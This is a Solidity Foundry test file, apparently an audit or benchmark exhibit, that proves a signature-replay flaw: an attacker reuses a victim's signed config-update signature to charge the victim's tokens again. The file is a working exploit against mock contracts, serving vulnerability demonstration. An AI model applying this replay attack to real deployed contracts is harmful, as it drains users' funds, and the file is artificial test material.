// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_420_L00_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    uint256 constant CREATE_COST = 100e18;
    uint256 constant UPDATE_COST = 100e18;

    address victim;
    address attacker;
    bytes32 pid;
    bytes32 reqId;

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        attacker = address(0xBEEF);

        mockToken.mint(victim, 1000e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        _setupProtocol();
        _createVictimDeployment();

        string memory cfg = "updated-config";
        bytes memory sig = _signUpdate(cfg);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, cfg, sig);
        uint256 afterFirst = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqId, cfg, sig);

        assertEq(mockToken.balanceOf(victim), afterFirst - UPDATE_COST, "replay did not charge victim again");
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), CREATE_COST);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
    }

    function _createVictimDeployment() private {
        pid = keccak256("victim-project");
        string memory proposal = "proposal";
        string memory server = "server";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, server);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(victim);
        reqId = blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), server, address(mockToken), sig
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqId);
    }

    function _signUpdate(string memory cfg) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
